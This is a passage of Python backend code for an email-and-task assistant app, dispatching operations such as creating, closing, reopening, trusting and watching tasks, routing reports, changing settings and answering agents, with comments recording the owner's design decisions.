    return {'taskId': tid, 'ref': task_ref(tid)}


# ── shared operations (operations.py): propose, edit, confirm once, and the durable record ──────
class OperationBody(BaseModel): kind: str; target: int; params: dict = {}
class OperationEdit(BaseModel): params: dict
class OperationConfirm(BaseModel): version: int
class DiscussBody(BaseModel): body: str; actor: str = 'owner'

# EVERY ACT LEAVES A RECEIPT (Stream B, the owner 2026-10-18): the task page's presses run down this road, and the receipt says what was
# done (concierge.receipt_turn) - never a Take it back (the owner, 2026-10-19): a wrong Mark done is put right with Reopen task
# ...and a press that went through is a badge on its card, not a line in the chat (the owner, 2026-10-22: "we don't need that text ever")

def _run_operation(op: dict, background: BackgroundTasks):
    """The shared handler for each kind."""
    out = _run_kind(op, background)
    # ...and a move on a watched task, from a card, a chip, the phone or the walk, ends the watch as the page's own press does (watch_ends)
    if op['kind'] not in WATCH_KEEPS:
        tid = op['target'] if op.get('targetKind') == 'task' else _item_tid(op) if op.get('targetKind') == 'item' else None
        if tid:
            from . import watch
            try: watch.stop(store, int(tid), ACTOR)
            except Exception as e: logger.debug(f'watch not ended after {op["kind"]} - {e}')
    return out

# what is not a move on the task: Watch it itself, the Assistant's own watch for a reply (asks.py), a note, a checklist tick - and Trust, a press
# on a person, not on the task's work (origin.held_tasks): his page's Trust ended a watch his phone's left standing, and the line it says
# ("this task is watched", task_trust) read false on one road. His words or Send to agent make a watched task his (general.take_line)
WATCH_KEEPS = frozenset({'task.watching', 'task.watch', 'task.comment', 'task.check', 'task.checklist', 'routing.remember', 'task.trust'})

def _item_tid(op: dict):
    key = str((op.get('params') or {}).get('key') or '')
    if key.startswith('task:') and key[5:].isdigit(): return int(key[5:])
    from . import funnel
    try: return (funnel.item_for_key(store, key) or {}).get('tid') if key else None
    except Exception: return None

def _start_on_item(start, p: dict, where) -> dict:
    """THE ONE START FROM AN ITEM WITH HIS WORDS (the owner, 2026-11-30: "it should have the advisor idea and then what i typed in"; "we went through
    this 40 times"): a mail, an FYI, a report, a dashboard, a routine's run or an Advisor idea. `start(body)` makes the item's task and hands its
    agent `body` - his exact words (`instructions`), his files and the AI he chose - by the dispatch door, so his line is drawn as his under the
    item (conversation.started_by, the arrival) and the agent reads the item as its material, then his words (general.prompt_parts). The other
    items on his box (`also`, an FYI handful's lines) join the task as its material before his words are heard (_dispatch_task_to_its_agent).
    Pressed again while its agent works, his words are his next line to it - never a refusal."""
    body = DispatchBody(kind=str(p.get('kind') or 'general'), instruction=str(p.get('instructions') or '').strip() or None, files=p.get('files') or [],
                        agent=p.get('agent'), brain=p.get('brain'), pick=p.get('pick'), model=p.get('model'), line_id=p.get('line_id'),
                        also=[int(m) for m in p.get('also') or []])
    try: return start(body)
    except HTTPException as e:
        if e.status_code != 409 or not body.instruction or not (tid := where()): raise
        from . import general
        _bring(tid, body.also)
        if ai := body.pick or (f'cli:{body.brain}' if body.brain else ''): _take_ai(tid, ai, body.model)      # ...on the AI he chose with them
        general.to_agent(store, tid, body.instruction, ACTOR, frm='owner', files=body.files or None)
        return {'taskId': tid, 'ref': task_ref(tid), 'existing': True}

def _bring(tid: int, also: list) -> None:
    "The other items on his box, made task `tid`'s own - and his to hand over: his press vouches for them as for the item (senders.hand_over)."
    from .reshape import bring
    if (put := bring(store, tid, also, 'handed to the agent with the item it was on his box with', ACTOR)):
        from .senders import hand_over
        hand_over(store, tid, put, ACTOR)

def _run_kind(op: dict, background: BackgroundTasks):
    """The shared handler for each kind - the same code the task page and the timeline run."""
    kind, tid, mid, p = op['kind'], op['target'], op['target'], op['params'] or {}
    # TRUST AND START (the owner, 2026-10-22: "if i hit go then it should start anyway"): the owner's word on the sender first - the
    # page's Trust them - then the very start that was refused, so one press does both
    if p.get('trust') and op.get('targetKind') == 'task' and store.get_task(tid):
        if not p.get('trust_seen'): raise ValueError('nobody was trusted: this press does not say whose words it was drawn for - open the task and trust them there')
        _vouch(tid, seen=str(p['trust_seen']))
    if kind == 'task.create_from_message':
        k = str(p.get('kind') or 'task').lower()
        # WHAT THE OWNER SAID IN THE AGENT BOX starts it with those words (the owner, 2026-10-23): the chat road opened on the task's
        # own summary and dropped them. Said nothing and chose nothing, it is the chat road as it always was - the item is the ask
        if k == 'general' and any(p.get(f) for f in ('instructions', 'agent', 'pick', 'model', 'files', 'also')):
            return _start_on_item(lambda body: dispatch_message(mid, body, background), p, lambda: (store.get_message(mid) or {}).get('TaskId'))
        if k == 'general': return chat_message(mid, background)
        if k == 'coding':
            out = _start_on_item(lambda body: dispatch_message(mid, body, background), p, lambda: (store.get_message(mid) or {}).get('TaskId'))
            # a repository still to choose is a decision, not a start: the item stays where it is (PW-135)
            if out.get('dispatch') == 'needs_repo':
                raise operations.Halt(f"{out.get('ref') or 'it'} needs a repository first - {out.get('reason') or 'pick one'}", out)
            return out
        return mine_message(mid, MineBody(kind='task', title=p.get('title')), background)
    if kind == 'idea.act':
        # HIS WORDS START IT (the owner, 2026-11-30: "it should have the advisor idea and then what i typed in"): the idea makes the task - Came
        # from the idea, its words the agent's material (assistant.idea_material) - and his line starts its agent by the road a mail's box takes
        if not str(p.get('instructions') or '').strip(): return assistant.act(store, tid, str(p.get('verb') or ''), ACTOR)
        def made(body):
            out = assistant.act(store, tid, str(p.get('verb') or ''), ACTOR, start=False)
            return out | _dispatch_task_to_its_agent(out['taskId'], body, background) if out.get('taskId') else out
        return _start_on_item(made, p, lambda: (assistant.linked_task(store, tid, {}) or {}).get('TaskId'))
    if kind == 'message.file': return file_message(mid, NotATaskBody(learn=bool(p.get('learn', True))), background)
    if kind == 'message.reply': return open_reply(mid, None)
    if kind == 'dispatch.prepare':
        # ...through the task's own dispatch DOOR, not the handler underneath it: the door is where a
        # repository the agent cannot open becomes a decision (`needs_repo`) instead of a 422. Calling
        # the handler directly skipped that, so the task page's Start showed "422: I could not tell which
        # checkout this belongs in" as a dead end - and its advice named a task menu the card redesign
        # had already removed (the owner, 2026-09-22: "don't see anywhere on agent or task to choose repo").
        out = dispatch_task(tid, DispatchBody(kind=p.get('kind'), agent=p.get('agent'), brain=p.get('brain'), pick=p.get('pick'),
                                              instruction=p.get('instructions'), model=p.get('model'), files=p.get('files') or []), background)
        if out.get('dispatch') == 'needs_repo':
            raise operations.Halt(f"{out.get('ref') or 'it'} needs a repository first - {out.get('reason') or 'pick one'}", out)
        return out
    if kind == 'task.set_kind':
        t = store.get_task(tid) or {}
        # A GOAL OR NOT (spec 2026-10-12): "that was a task, not a goal" and "make this a goal" are kind corrections like any, taught on
        # the same curve. A goal let go keeps its boxes as plain boxes; a task made a goal takes its ask as what done looks like and
        # the planner proposes steps when it has none.
        if str(p.get('kind')) == 'goal':
            from . import goals
            store.update_task(tid, {'DoneWhen': t.get('DoneWhen') or t.get('Summary') or t.get('Title') or ''}, ACTOR); store.tag_task(tid, 'goal', actor=ACTOR)
            if not store.task_checklist(tid): goals.plan_later(store, tid, goals.words(store.get_task(tid)))
            if p.get('learn', True): _teach_routing(tid, 'kind', 'goal', background=background)
            return {'kind': 'goal'}
        if str(p.get('kind')) == 'task' and is_goal(t):
            store.update_task(tid, {'DoneWhen': None}, ACTOR); store.tag_task(tid, 'goal', on=False, actor=ACTOR)
            if p.get('learn', True): _teach_routing(tid, 'kind', 'task', background=background)
            return {'kind': 'task'}
        if str(p.get('kind')) == 'task': return not_coding(tid, NotATaskBody(learn=bool(p.get('learn', True))), background)
        # ...and every other kind down the task page's own road, not a bare field write. Writing
        # the column directly skipped BOTH things the PATCH does: it taught nothing (so "hand it
        # to the assistant" from a card was the one reclassification that never reached either
        # memory) and it left a live session attached to a task that had changed worker mode.
        update_task(tid, TaskBody(Kind=str(p.get('kind'))), background)
        return {'kind': p.get('kind'), **_start_chosen(tid, str(p.get('kind')), t.get('Kind'), background)}
    if kind == 'task.not_a_task': return not_a_task(tid, NotATaskBody(learn=bool(p.get('learn', True))), background)
    if kind == 'routing.remember':
        # the assistant teaching the routing memory in words, which it could not do at all: it could
        # keep a free-text fact (memory.remember) that every verdict then reads, but not a SCOPED,
        # weighted one about this sender and this field. Teaching only - the task is not moved.
        from . import routingmemory as rmem
        field, value = str(p.get('field') or '').strip().lower(), str(p.get('value') or '').strip()
        if field not in rmem.FIELDS: raise HTTPException(422, f"a routing lesson is about {', '.join(rmem.FIELDS)} - not {field or 'nothing'}")
        if not value: raise HTTPException(422, 'say what it should have been')
        if not store.get_task(tid): raise HTTPException(404, 'task not found')
        taught = _teach_routing(tid, field, value, background=background)
        if not taught: return {'field': field, 'value': value, 'learned': 0, 'already': True}
        store.add_comment(tid, ACTOR, 'human', f'You told the assistant: work like this is {field} {value}. Triage learns from it.')
        return {'field': field, 'value': value, **taught}
    # THE APP ITSELF, BY NAME (the assistant-runs-the-app design, 2026-09-18). Each handler runs the road
    # the tab's own button runs and audits as the assistant; the receipt says what it did (no undo - the owner, 2026-10-19).
    if kind in ('report.run', 'report.pause', 'report.resume', 'report.route', 'report.edit', 'report.delete'):
        src = store.get_source(tid)
        if not src or src.get('Channel') != 'report': raise HTTPException(404, 'no such report')
        cfg = json.loads(src.get('ConfigJson') or '{}') or {}
        title = cfg.get('title') or src.get('Address')
        if kind == 'report.run':
            from . import remote_assistant
            out = _rerun_report(tid, asked=remote_assistant.asking(), by='assistant')
            return {**out, 'title': title}
        if kind in ('report.pause', 'report.resume'):
            on = kind == 'report.resume'
            store.save_source({'SourceId': tid, 'Active': int(on)}, ACTOR)
            store.audit('source', tid, 'resume' if on else 'pause', 'assistant', detail={'title': title})
            return {'title': title, 'active': on}
        if kind == 'report.route':
            # one line of the route card - the same card the Reports page edits (the owner, 2026-09-27)
            from .reports import full_route, route_words, set_line
            line = str(p.get('line') or '').strip().lower()
            try: new = set_line(cfg, line, str(p.get('how') or '').strip().lower(), str(p.get('when') or ''),
                                str(p.get('rule') or '').strip().lower(), p.get('count'), str(p.get('text') or ''))
            except ValueError as e: raise HTTPException(422, str(e))
            prev = full_route(cfg)[line]
            # ...and who gets it, the same box the card's "to - who gets it" fills (the owner, 2026-11-02): an address, placed by the chat
            # (concierge.route_to) - a send line's gate stays the card's own (reports.GATE unless the owner set another)
            to = str(p.get('to') or '').strip()
            if to and line in ('send', 'alert'):
                k = 'deliver' if line == 'send' else 'alert'
                new[k] = {**(new.get(k) or {}), 'channel': 'email', 'to': to}
            store.save_source({'SourceId': tid, 'ConfigJson': json.dumps(new)}, ACTOR)
            store.audit('source', tid, 'route', 'assistant', detail={'title': title, 'line': line, 'from': prev, 'to': new['route'][line],
                                                                     **({'recipient': to} if to else {})})
            return {'title': title, 'route': route_words(new), **({'to': to} if to and line in ('send', 'alert') else {})}
        if kind == 'report.edit':
            patch = p.get('config') if isinstance(p.get('config'), dict) else {}
            if not patch: raise HTTPException(422, 'say what to change - config is the keys to change')
            if 'title' in patch and not str(patch['title'] or '').strip(): raise HTTPException(422, 'a report needs a title')
            new = {**cfg, **patch}
            from .reports import OWNER_SAVES_CODE, code_in
            if code_in(new) != code_in(cfg): raise HTTPException(422, f'Not changed: {OWNER_SAVES_CODE}.')
            store.save_source({'SourceId': tid, 'ConfigJson': json.dumps(new)}, ACTOR)
            store.audit('source', tid, 'edit', 'assistant', detail={'title': title, 'changed': sorted(patch)})
            return {'title': new.get('title') or title, 'changed': sorted(patch)}
        out = delete_source(tid)                       # the page's own Remove: kept under Recently deleted, with Restore
        store.audit('source', tid, 'delete', 'assistant', detail={'title': title})
        return {'title': title, 'deleted': out.get('deleted') or True}
    if kind == 'setting.set':
        from . import settings_schema
        key = str(p.get('setting') or '').strip()
        meta = settings_schema.knobs().get(key)
        if not meta: raise HTTPException(422, f'{key or "that"} is not a setting the schema knows')
        raw = p.get('value')
        v = _normalize_setting(key, str(raw if raw is not None else '').strip())
        prev = store.get_setting(key)
        store.set_setting(key, v, ACTOR)
        store.audit('setting', 0, 'set', 'assistant', detail={'key': key, 'from': prev, 'to': v})
        said = settings_schema.describe(key, v)
        if key == hub_agents.DEV_MODE: live_bus.emit(live_bus.FEED)     # the screens read capabilities again: coding comes or goes
        return {'key': key, 'label': meta['label'], 'value': v, 'said': said}
    if kind in ('connection.test', 'connection.pause', 'connection.resume'):
        c = store.get_connector(tid)
        if not c: raise HTTPException(404, 'connector not found')
        name = c.get('Name') or c.get('Type')
        if kind == 'connection.test':
            from .channels import test_connector
            out = test_connector(store, tid)
            store.audit('connector', tid, 'test_ok' if out.get('ok') else 'test_failed', 'assistant', detail=out.get('detail'))
            if not out.get('ok'): _failed_test(tid, name, out)
            # `answered`, not `ok`: a test that heard nothing still RAN - ok=False made it a failed act, and the owner was
            # told "the action did not complete" instead of what the connection said (2026-09-29 audit)
            return {'name': name, 'answered': bool(out.get('ok')), 'detail': out.get('detail')}
        on = kind == 'connection.resume'
        store.save_connector({'ConnectorId': tid, 'Active': int(on)}, ACTOR)
        store.audit('connector', tid, 'resume' if on else 'pause', 'assistant', detail={'name': name})
        return {'name': name, 'active': on}
    if kind == 'script.start':
        return {'script': str(p.get('name') or '')}
    if kind == 'task.complete':
        # the same close the PATCH road does: the pending draft is dismissed and the agent on it is stopped
        from . import concierge
        if not store.get_task(tid): raise HTTPException(404, 'task not found')
        # ...a Close out Send's close goes through the one gate: kept open, and said why, while anything on it still waits on the owner
        if p.get('after_send'): return concierge.close_after_send(store, tid, ACTOR)
        # what came of work done off the app - "I called him" - is the close-out itself, so it is written on the task
        note = str(p.get('note') or '').strip()[:4000]
        if note: store.add_comment(tid, ACTOR, 'human', f'Closed out: {note}')
        # ...and whether a reply drafted for a yes went unsent with it - the receipt says so, never a bare "closed" (F24)
        rv = store.pending_review(tid, live_only=False) or {}
        unsent = str(rv.get('Kind') or '') in ('draft', 'draft_reply', 'reply', 'slot')
        return {'status': 'done', 'already': not concierge.close_task(store, tid, ACTOR), **({'unsent': True} if unsent else {})}
    if kind == 'task.reopen':
        if not store.get_task(tid): raise HTTPException(404, 'task not found')
        # ONE REOPEN (T13): back in progress, and an old Remind me date cleared - it reopened straight into Upcoming
        from . import general
        general.reopen(store, tid, ACTOR, 'reopen', also=('waiting', 'in_progress')); return {'status': 'open'}
    # THE TASK PAGE AS TOOLS (2026-09-25): each is the page's own handler, so the card and the click agree
    if kind == 'task.update':
        from .processing_order import known, level
        want = {'Priority': str(p.get('priority') or '').lower() or None, 'Title': str(p.get('title') or '').strip()[:200] or None}
        if want['Priority'] and not known(want['Priority']):
            raise HTTPException(422, f"priority is regular, important or urgent - not {p.get('priority')!r}")
        if want['Priority']: want['Priority'] = level(want['Priority'])      # an older word (high, normal, low) lands on its new one
        # A STRICT CONTRACT (concierge.task_contract): a value off it is refused with the allowed ones, never guessed
        # ...and the due day (B18, 2026-10-11): the late line's "Move the due day" had no road - triage was the only writer of it
        from . import concierge, remind
        try: c = concierge.task_contract(store, kind, tid, p)
        except ValueError as e: raise HTTPException(422, str(e))
        # ...and '' is the page's "unassigned" (assignee none): nobody holds it, a change like any other
        if 'assignee' in c: want['Assignee'] = c['assignee']
        want, day = {k: v for k, v in want.items() if v is not None}, c.get('due')
        due = day is not None
        if not want and not due: raise HTTPException(422, 'say what to change - priority, title, who owns it or the due day')
        if want: update_task(tid, TaskBody(**want), background)
        if due: remind.set_due(store, tid, day, ACTOR); want['DueAt'] = day or 'none'
        return {'taskId': tid, 'changed': want}
    if kind == 'task.set_repo': return set_task_repo(tid, RepoBody(repo=str(p.get('repo') or '').strip() or None), background)
    if kind == 'task.check':
        from . import concierge
        try: hit = concierge.task_contract(store, kind, tid, p)['item']
        except ValueError as e: raise HTTPException(422, str(e))
        if p.get('note') is not None:
            store.note_checklist_item(tid, hit['id'], str(p['note']), ACTOR)
            if p.get('done') is None: return {'taskId': tid, 'item': hit['text'], 'note': str(p['note'])}
        on = str(p.get('done', True)).lower() not in ('false', '0', 'no')
        out = tick_checklist(tid, hit['id'], ChecklistTick(done=on))
        return {**(out if isinstance(out, dict) else {}), 'item': hit['text'], 'done': on}
    if kind == 'task.checklist':
        from . import slots
        items, emails, drop = p.get('items'), p.get('emails'), p.get('drop')
        if p.get('add') and not isinstance(items, list):
            add = p['add'] if isinstance(p['add'], list) else [p['add']]
            new = store.merge_task_checklist(tid, [str(x) for x in add], ACTOR)
            if not emails and not drop: return {'taskId': tid, 'checklist': store.task_checklist(tid), 'added': len(new)}
        if not isinstance(items, list) and not emails and not drop: raise HTTPException(422, 'say the new list (items), emails to add or emails to drop')
        # plain items and emails are edited apart: a reworded list never deletes an email by leaving it out
        if isinstance(items, list): store.set_task_checklist(tid, [str(x) for x in items] + [i['text'] for i in slots.all_(store, tid)], ACTOR)
        added = slots.add(store, tid, emails, ACTOR) if emails else []
        gone = {str(x).strip().casefold() for x in (drop or [])}
        for i in slots.open_(store, tid):
            if str(i['out'].get('to')).casefold() in gone: slots.drop(store, tid, i['id'], ACTOR)
        return {'taskId': tid, 'checklist': store.task_checklist(tid), 'added': len(added)}
    if kind == 'task.comment':
        comment(tid, TextBody(body=str(p.get('text') or '').strip()))
        return {'taskId': tid}
    if kind == 'task.handoff':
        from . import concierge
        t = store.get_task(tid)
        if not t: raise HTTPException(404, 'task not found')
        msgs = store.list_messages(tid)
        try: return concierge.forward_item(store, {'tid': tid, 'mid': msgs[-1]['MessageId'] if msgs else None, 'title': t.get('Title'),
                                                    'who': msgs[-1].get('FromName') if msgs else None, 'key': f'task:{tid}'},
                                           str(p.get('who') or ''), str(p.get('note') or ''), ACTOR)
        except ValueError as e: raise HTTPException(422, str(e))
    if kind == 'task.merge':
        import re as _re
        into = _re.search(r'(\d+)', str(p.get('into') or ''))
        if not into: raise HTTPException(422, 'name the task it is the same job as (TQ-0123)')
        return merge_task_api(tid, MergeBody(into=int(into.group(1))))
    # ...the message the page asked about when it names one (its "Ask the sender" answers the mail on screen, not the newest)
    if kind == 'task.clarify':
        return clarify_with_sender(tid, ClarifyBody(body=str(p.get('text') or ''), message_id=int(p['message_id']) if str(p.get('message_id') or '').isdigit() else None))
    # the owner vouching for a stranger's task (origin.raise_to) - a page press only: not in toolcatalog.PURPOSE, so no chat can vouch
    if kind == 'task.trust': return task_trust(tid, str(p.get('scope') or ''), str(p.get('seen') or ''))
    if kind == 'agent.continue': return continue_work(tid, ContinueBody(note=str(p.get('note') or '') or None, context=str(p.get('context') or '') or None,
                                                                         images=prompt_images(p.get('images'))))
    if kind == 'review.reject': return decide(tid, DecideBody(verb='reject'))
    if kind == 'hub.publish':
        from . import handbook
        _require_hub_enabled()
        return handbook.post(store, str(p.get('title') or ''), str(p.get('body') or ''), str(p.get('topic') or ''),
                             str(p.get('kind') or 'new_idea'), 'assistant', None, clip=True, why_earned=str(p.get('why_earned') or ''))
    if kind == 'task.watch':
        from . import asks
        try: return asks.watch_task(store, tid, p.get('what') or 'any')
        except ValueError as e: raise HTTPException(422, str(e))
    if kind == 'task.defer':
        from . import remind
        try: return remind.set_reminder(store, tid, p.get('until'), ACTOR)
        except ValueError as e: raise HTTPException(422, str(e))
    # Watch it (watch.py): kept open under Watching, walked after Tasks - nothing is sent; `off` is the same button pressed on a watched task
    if kind == 'task.watching':
        from . import watch
        if p.get('off'): return {'taskId': tid, 'watching': False, 'stopped': watch.stop(store, tid, ACTOR)}
        try: done = watch.watch(store, tid, ACTOR)
        except ValueError as e: raise HTTPException(404 if 'not found' in str(e) else 409, str(e))
        # ...and what it teaches, when it overturns triage: someone else's to handle, kept in sight - one line, or none (2026-11-12)
        if (was := operations.verdict_of_task(store, tid)[0]) and was != 'watch':
            _teach_line(tid, 'watch', f'triage called it {was}; the owner put it under Watching - someone else is handling it', background)
        return done
    # the assistant's proposals (concierge.PROPOSALS): each runs the same code the page's own button runs
    if kind == 'task.create_from_text':
        from . import concierge
        # ...Dual, as he said it to the Assistant or his own phone chat - New's switch, set in words
        from .debate import auto
        try: duo = {'debate': auto(store)} if p.get('dual') else {}
        except ValueError as e: raise HTTPException(422, str(e)) from e
        return concierge.handoff_task(store, str(p.get('text') or ''), str(p.get('kind') or 'coding'), ACTOR, title=p.get('title'),
                                      repo=str(p.get('repo') or '') or None, said=p.get('said'), **duo,
                                      files=p.get('files'))     # ...saved uploads, as the door that took them checked (prompt_images)
    if kind == 'task.setup':
        from . import concierge
        return concierge.setup_task(store, str(p.get('text') or ''), ACTOR, title=str(p.get('title') or ''), said=p.get('said'), files=p.get('files'))
    if kind == 'message.archive': return file_message(mid, NotATaskBody(learn=False, archive=True), background)
    if kind == 'preference.exclude_sender': return not_mine(mid, NotMineBody(scope=str(p.get('scope') or 'sender')), background)
    # the bigger hammer, down the SAME road the card's own button took (ignore_sender, how='rule')
    if kind == 'preference.sender_rule': return ignore_sender(mid, IgnoreSenderBody(how='rule'), background)
    # the bigger hammer, down the SAME road the card's own button took (ignore_sender, how='rule')
    if kind == 'preference.sender_rule': return ignore_sender(mid, IgnoreSenderBody(how='rule'), background)
    if kind == 'calendar.prepare':
        # the meeting card's Prepare, from the row, the phone or a lit chip: the event as the rail holds it (funnel.calendar_items)
        from . import funnel
        key = str(p.get('key') or ''); item = funnel.next_item(store, key, include_surfaced=True) or funnel.item_for_key(store, key)
        e = (item or {}).get('event')
        if not e: raise HTTPException(404, 'that meeting is not on the rail any more')
        return calendar_prepare(MeetingPrepBody(**{k: e.get(k) for k in ('subject', 'start', 'end', 'where', 'organizer', 'about')},
                                                who=[w for w in e.get('who') or [] if w], link=e.get('join'),
                                                instruction=str(p.get('text') or '') or None), background)
    if kind == 'calendar.answer':
        # THE CALENDAR'S ANSWERS, by words (a phone chat; on the desk the words only light the row's button): Accept and Decline drafted for
        # his Send, never sent; a new time or a time to meet his ask to the task's agent (_cal_ask)
        from . import calwrite
        m = store.get_message(mid)
        if not m: raise HTTPException(404, 'that message is gone')
        if (act := str(p.get('act') or '')) not in calwrite.ONE_PRESS: return _cal_ask(mid, act)
        try: return calwrite.draft(store, mid, act, actor=ACTOR)
        except calwrite.NoAccess as e: raise outbound.Fixable(str(e), e.fix['label'], e.fix['href'])
        except ValueError as e: raise HTTPException(422, str(e))
    if kind in ('task.let_go', 'task.elsewhere'):
        # THE SLIPPED ANSWERS (spec 2026-10-12): each is an outcome. The item is the rail's card (a person's step, or a thread with a follow-up
        # on it); the person is its `who_email`, the ledger's key. A chase is no answer here: the nudge is the task's agent's card,
        # and the agent raises the nudge as its card (the owner, 2026-11-27: "side model should never work in agent canvas")
        # ...never `assistant` here: imported in this function it is a local name of all of it (the button stress, 2026-11-02)
        from . import funnel, outcomes, rulebook
        key = str(p.get('key') or ''); item = funnel.next_item(store, key, include_surfaced=True) or funnel.item_for_key(store, key)
        if not item: raise HTTPException(404, 'that one is not on the rail any more')
        # ...and only while it IS slipped, or a watch back after a quiet week (watch.py) whose Let it go drops the task
        quiet = item.get('lane') != 'forgotten' and rulebook.quiet_watch(store, item)
        if item.get('lane') != 'forgotten' and not (quiet and kind == 'task.let_go'):
            raise HTTPException(409, 'That one is not slipped any more - they wrote back, or it moved on. Nothing was changed.')
        who, tid_, iid, text = str(item.get('who_email') or ''), item.get('tid'), item.get('idea'), str(p.get('text') or '').strip()[:300]
        task_ = store.get_task(tid_) if tid_ else None
        step = bool(task_ and str(task_.get('Assignee') or '').startswith('person:') and task_.get('Status') not in ('done', 'dropped'))   # a step somebody owes
        # ...and a watched task let go is put down the same way: the owner's press, nobody chasing it further (watch.py)
        step = step or bool(quiet and task_ and task_.get('Status') not in ('done', 'dropped'))
        # Let it go is a turn-down on the follow-up; answered elsewhere is a done. Only a step somebody OWES is dropped or closed -
        # a thread's own task is never touched for its follow-up (the review, 2026-10-12)
        if iid: assistant.act(store, iid, 'dismiss' if kind == 'task.let_go' else 'done', ACTOR)
        # ...and closed through the one close (concierge.close_task), so a draft or an agent on it goes with it
        status = 'put down'
        if step:
            from . import concierge
            let = kind == 'task.let_go'; status = 'dropped' if let else 'done'
            concierge.close_task(store, tid_, ACTOR, status=status,
                                 note='Let it go - nobody is chasing this further.' if let else f"Answered elsewhere{': ' + text if text else ''}.")
        outcomes.record(store, 'chase.let_go' if kind == 'task.let_go' else 'chase.elsewhere', 'task' if tid_ else 'message', tid_ or item.get('mid') or 0, ACTOR,
                        facts={'who': who, **({'where': text} if text else {})})
        return {'status': status, 'who': who}
    if kind == 'item.settle':
        from . import funnel, verdicts
        verb = str(p.get('verb') or 'done')
        out = funnel.settle(store, str(p.get('key')), verb, ACTOR, p.get('hours'),
                            expected_context=p.get('processing_context'))
        # "done" on a task-backed item IS Mark done - the one close (concierge.close_task): drafts retired, the agent
        # stopped, off the rail. It used to close the task and leave its agent running (the owner, 2026-09-24).
        if verb == 'done' and p.get('tid'):
            from . import concierge
            rv = store.pending_review(int(p['tid']), live_only=False) or {}
            if concierge.close_task(store, int(p['tid']), ACTOR):
                out['closed'] = int(p['tid'])
                if str(rv.get('Kind') or '') in ('draft', 'draft_reply', 'reply', 'slot'): out['unsent'] = True      # (F24)
        return out
    if kind == 'review.approve':
        if not store.get_review(tid): raise HTTPException(404, 'review not found')
        # a close-out's yes carries the reply waiting beside it - the chat's and the phone's one "Close out"
        from . import proposals
        rv = store.get_review(tid)
        closeout = rv.get('Kind') == 'action' and proposals._action(rv) in proposals.CLOSEOUT
        out = decide(tid, DecideBody(verb='approve', reply_text='' if closeout else None, anyway=bool(p.get('anyway')), closes=bool(p.get('close'))))
        # ...with what the failure knows about the way on - GitHub's own offers (Update branch, Re-run checks) and a grant the
        # token lacks - which the chat and the phone draw as its choices (concierge.recover); a bare RuntimeError dropped both
        if not out.get('ok'):
            raise operations.Halt(out.get('send_error') or 'the reply was not sent',
                                  {k: out[k] for k in ('offers', 'refused', 'needs') if out.get(k)} | {'rid': tid}
                                  | ({'fix': out['send_fix']} if out.get('send_fix') else {}))
        # A REPLY THAT DID NOT LEAVE IS NOT DONE (2026-09-29): the verdict comes back ok with the review still pending and the
        # error in send_error - a send that threw, or one the provider never answered - and that was receipted "Done" and
        # settled off the walk. A close-out whose merge landed but whose reply failed did happen; it says so beside it.
        if out.get('status') == 'pending' and out.get('send_error'):
            # ...with its fix: dropped here, a send confirmed in chat with no mailbox never offered Connect a mailbox (2026-10-18)
            raise operations.Halt(out['send_error'], {'delivery': out.get('delivery') or 'failed', 'unsent': True, 'rid': tid}
                                  | ({'fix': out['send_fix']} if out.get('send_fix') else {}))
        if out.get('send_error'): out = {**out, 'reply_error': out['send_error']}
        # SEND AND CLOSE (the owner, 2026-11-03: "button send and close and send without closing"): `close` closes the task once the reply
        # went, through the one gate (concierge.close_after_send) - kept open, and said why, only while something else on it waits on him
        if p.get('close') and rv.get('TaskId') and not out.get('reply_error'):
            from . import concierge
            out = {**out, **(out.pop('shut', None) or concierge.close_after_send(store, int(rv['TaskId']), ACTOR))}
        return out
    if kind == 'agent.answer':
        # the exact outstanding request of the run that asked (PW-138/139); nothing asked = the waiting room (PW-140)
        from . import general, workerstate
        # ...in the owner's words, never a "yes" made up for them (B12, 2026-10-11): an empty answer reached a permission
        # prompt as yes, and "which branch?" as the word yes
        said = str(p.get('text') or '').strip()             # ...its lines kept: each may be the answer to a question of its own
        if not said: raise ValueError('say what to tell the agent')
        out = general.to_agent(store, tid, said, ACTOR, frm='owner', request='open', owner=p.get('owner') or None, target=p.get('target') or None,
                               files=prompt_images(p.get('files')) or None, wait=False)
        if out['state'] == 'no_request': return waitroom_add(tid, {'text': said, 'owner': p.get('owner'), 'files': p.get('files')})
        if not workerstate.accepted(out) and not out.get('kept'): raise RuntimeError(f"{out['state']}: {out.get('why') or ''}")
        return out
    # THE OWNER'S NEXT PROMPT TO AN AGENT AT WORK (the owner, 2026-11-02: "send a new prompt into the general/coding agent"): the page's
    # Tell the agent - typed in now when it is parked at its prompt, else held in the waiting room and typed at its next stop
    if kind == 'agent.tell':
        said = ' '.join(str(p.get('text') or '').split())
        if not said and not p.get('files'): raise ValueError('say what to tell the agent')
        return waitroom_add(tid, {'text': said, 'owner': p.get('owner'), 'files': p.get('files')})
    # the page's "Stop and save" (TasksView.wrapUp posts close=False): the agent ends, the task stays
    if kind == 'agent.stop': return _wrap_task(tid, False) if p.get('wrap') else stop_task_agent(tid)
    if kind == 'report.rerun':
        from . import remote_assistant
        return _rerun_report(tid, asked=remote_assistant.asking(), by='assistant')
    if kind == 'memory.remember':
        # ...what the owner says is kept in his words under its subject, and replaces what he said before on it (memory.remember)
        try: return {'learned': memory.remember(store, str(p.get('note') or ''), str(p.get('subject') or ''), str(p.get('about') or ''),
                                                signature=bool(p.get('signature')), doc=str(p.get('doc') or ''))}
        except ValueError as e: raise HTTPException(422, str(e))
    if kind == 'memory.wrong':
        how = str(p.get('how') or 'wrong').strip().lower()
        try: return memory.mark(store, str(p.get('key') or ''), how)
        except LookupError as e: raise HTTPException(404, str(e))
        except ValueError as e: raise HTTPException(409, str(e))
    if kind == 'people.relate':
        from . import orgchart
        try: return orgchart.relate(store, p.get('who'), p.get('relation'), p.get('owns'), p.get('drops'), bool(p.get('forget')), ACTOR)
        except ValueError as e: raise HTTPException(422, str(e))
    if kind == 'task.split' and isinstance(p.get('second'), dict):
        # the task page's Split (Reshape): both halves as the owner wrote them and the mails that go with the second - the page's own handler
        return split_task_api(tid, TaskSplitBody(second=SplitHalf(**p['second']), first=SplitHalf(**p['first']) if isinstance(p.get('first'), dict) else None,
                                                 move_message_ids=[int(x) for x in p.get('move_message_ids') or []]))
    if kind == 'task.split':
        from . import concierge, funnel
        item = (funnel.next_item(store, p['key']) if p.get('key') else None) or {'tid': tid, 'key': p.get('key')}
        return concierge.split_item(store, item, str(p.get('text') or ''), ACTOR)
    # SORT IT AGAIN and SEND OUT RESULTS as tools (2026-10-18): each runs the page's own handler - the row's retriage, the task
    # bar's Email someone - so a card and a click agree. The second only drafts: it waits in Close out for the owner's yes
